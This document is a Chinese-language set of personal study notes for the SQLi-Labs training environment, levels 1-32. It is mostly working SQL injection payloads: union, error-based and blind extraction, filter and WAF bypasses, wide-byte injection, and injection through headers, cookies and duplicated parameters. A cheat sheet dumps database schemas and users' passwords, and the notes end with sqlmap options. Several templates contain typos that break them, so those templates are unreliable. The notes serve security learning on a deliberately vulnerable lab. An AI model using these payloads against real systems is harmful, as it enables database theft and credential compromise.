# SQLi-Labs-Notes
Personal notes and payloads for SQLi-Labs 1-32
# 🛡️ SQLi-Labs 通关笔记 (Less 1-32)

> 环境：PHP + MySQL  
> 时间：2026.04  
> 范围：Less-1 至 Less-32 手工注入记录

---
## 通用步骤
- 库->表->字段->数据
## 1. 联合查询注入
- 页面特征：有回显

### Less-1 单引号字符型
- 闭合：`?id=1'` 报错 `''1'' LIMIT 0,1'`
- 列数：`order by 3` 正常，4 报错
- Payload：`?id=-1' union select 1,2,database()--+`

### Less-2 数字型
- 闭合：无需引号，`?id=1` 正常
- Payload：`?id=-1 union select 1,2,database()`

### Less-3 单引号+括号
- 闭合：`?id=1')` 正常
- Payload：`?id=-1') union select 1,2,database()--+`

### Less-4 双引号+括号
- 闭合：`?id=1")` 正常
- Payload：`?id=-1") union select 1,2,database()--+`

### less-11 post 联合查询**
- 位置：post表单
- 关键点：表单提交，用Burp抓包或直接在输入框注入。
- Payload:`uname=admin' union select .....`

---

## 2. 报错注入
- 页面特征:无回显，有报错

### Less-5 / Less-6 布尔盲注转报错
- 可用报错函数直接带出数据
- 模版：`?id=1' and extractvalue(1,concat(0x7e,database(),0x7e))--+`

### Less-12 双引号+括号报错
- 闭合：`?id=1")`
- Payload：`?id=1") and extractvalue(1,concat(0x7e,database(),0x7e))--+`

### less-13 POST 双引号括号报错入注
- 闭合:`")`
- 关键点：post注入,在burp抓包，无回显，用报错入注
- Payload:`uname=admin") union select .....`

### less-14 POST 双引号报错入注
-关键点：与less-13类似，仅闭合符号不同

### Less-17 密码更新处报错
- 注入点在 Password 字段
- Payload：`admin' and extractvalue(1,concat(0x7e,database(),0x7e))#`

---

## 3. 盲注
- 补充：ASCII范围：A~Z:65~90   a~z:97~122  数字0~9:48~57
- 页面特征:无报错，无回显

### Less-8 布尔盲注
- 判断依据：`You are in` 出现与否
- 判断长度：`?id=1' and length(database())=8--+`
- 猜解字符：`?id=1' and substr(database(),1,1)='s'--+`

### Less-9 / Less-10 时间盲注
- 无论输入什么页面都不变
- 延时判断：`?id=1' and if(length(database())=8,sleep(5),0)--+`

### less-15 POST 布尔盲注
- 闭合:`'`
- 关键点：无论显示什么，页面只显示登陆成功或者失败。用布尔盲注逐字符破解
- 判断依据：可利用bp响应长度来判断，看length变没变，判断对错。

### less-16 post 双引号括号时间盲注
- 闭合:`")`
- 关键点：页面没有任何变化，只能靠延时判断。

---

## 4. WAF 绕过专题

### Less-23 注释符过滤
- `#` 和 `--+` 被过滤
- 解决：用 `and '1'='1 闭合
- Payload：`?id=-1' union select 1,2,database() and '1'='1`

### Less-25 AND/OR 过滤
- 过滤 `and` 和 `or`
- 绕过：双写 `anandd`、`oorr` 或用 `&&`、`||`或大小写混淆
- Payload：`?id=-1' oorr 1=1--+`

### Less-26 空格/注释/关键字联合绞杀
- 空格、`/**/`、`and`、`or`、`#` 全过滤
- 解决：`%a0` 替代空格，`()` 替代注释闭合
- Payload：`?id=1'%a0union%a0select%a01,2,3%a0and('1'='1`

### Less-27 SELECT/UNION/空格 过滤
- 过滤 `select`、`union`
- 绕过：大小写混写 `sElEcT`，双写 `ununionion`,空格用`%0a`
- Payload：`?id=-1'%0auniOn%0asEleCt%0a1,2,database()--+`
### less-27a 闭合方式与less-27不同，其余一样

### less-28 select union组合过滤
- 过滤:`select union`,空格
- 绕过:`uniunion%0aselecton%0aselect`,`%0a`

--

## 5. 宽字节注入

### Less-32 GBK 宽字节
- 障碍：`addslashes()` 给单引号加反斜杠转义 `\'`
- 原理：`%df` 与 `%5c`（反斜杠）组合成汉字 `運`，吃掉转义符
- Payload：`?id=-1%df' union select 1,2,database()--+`

## 6. HTTP 头部注入
- 解释：登陆成功后，后端将你的某些请求信息记录在数据库中

### less-18 User-Agent 报错入注
- 位置：HTTP请求头`User-Agent`
- 闭合: `'`
- 关键点:输入正确的账号密码，注入点在UA.,不能用注释符，用`or '1'='1`闭合
- 方法:用bp拦截请求，在`User-Agent`中修改payload

### less-19 Referer 报错入注
- 注入点在refer，其余和less-18相同

### less-20 Cookie 联合查询注入
- 位置:Cookie中的`uname`参数
- 关键点:先用正确账号密码登陆一次，随后bp拦截任意请求并修改`Cookie`中的uname值

### less-21 Cookie Base64编码 括号闭合
- 位置:cookie中的`uname`参数
- 关键点：payload需要 **base64 编码**后放入cookie
- 流程：先构造payload->Base64编码->替换cookie值

### less-22 Cookie base64编码 双引号闭合
- 仅闭合方式与less-21不同

---

## 7.HTTP参数污染（HPP）
- 原理：一个参数被赋予两个及以上不同的值，不同的网站后端做出的处理方式是不同的

### less-29 HPP + 单引号闭合
- 原理：waf（tomcat）取第一个`id`,真实服务取最后一个`id`
- 闭合：`'`
- payload:`?id=1&id=1' union select 1,database(),3 --+
### less-30 HPP + 双引号闭合
### less-31 hpp + 双引号括号闭合
- 仅闭合方式不同,原理和less-29相同
  
## 8. 通用 Payload 速查

### 联合查询完整流程

查库：?id=-1' union select 1,2,group_concat(schema_name) from information_schema.schemata--+
查表：?id=-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database()--+
查列：?id=-1' union select 1,2,group_concat(column_name) from information_schema.columns where table_name='users'--+
查数据：?id=-1' union select 1,2,group_concat(username,':',password) from users--+

### 报错注入通用模版

查库: ?id=1' and extractvalue(1,concat(0x7e,database())) --+
查表名: ?id=1' and extractvalue(1,concat(0x7e,(select group_cocnat(table_name) from information_schema.tables where table_schema='security'))) --+
查字段: ?id=1' and extractvalue(1,concat(0x7e,(select group_cocnat(column_name) from information_schema.columns where table_name='users' and table_schema='security'))) --+
查帐号密码: ?id=1'and extractvalue(1,concat(0x7e,(select group_concat(username,0x7e,password) from uesrs))) --+

**通用二分法盲注模板**

猜测数据库名： admin' or ascil(substr(database(),1,1))>...  --+ #"..."代表ASCII中某一数值
猜表名：admin' or ascii(substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1))>... --+ #limit0,1=取第一个表....
猜表的数量: admin' or (select count(table_name) from information_sschema.tables where table_schema=database())=..
猜字段：admin' or ascii(substr((select column_name from information_schema.columns where table_schema=database() and table_name='users' limit 0,1),1,1))>... --+
猜数据； admin' or ascii(substr((select username from users limit 0,1),1,1))>.. #

**sqlmap简单用法**

cmd->D:->d:/sqlmap
公示:1.查什么:  --dbs 查数据库
              --tables 查表
              --columns 查字段
              --dump 查数据
    2.指定谁：  -D security 指定数据库
               -T users 指定表
               -C username,password 指定字段
    3.怎么查 -r 1.txx  加载post请求包
             --batch 自动确定
             --prefix "闭合符"  手动指定sql闭合符号
             --threads 10  多线程加速
             --technique B 指定用布尔盲注
             --risk 1/2/3  选择风险水平
             --level 1/2/3/4/5 选择等级水平
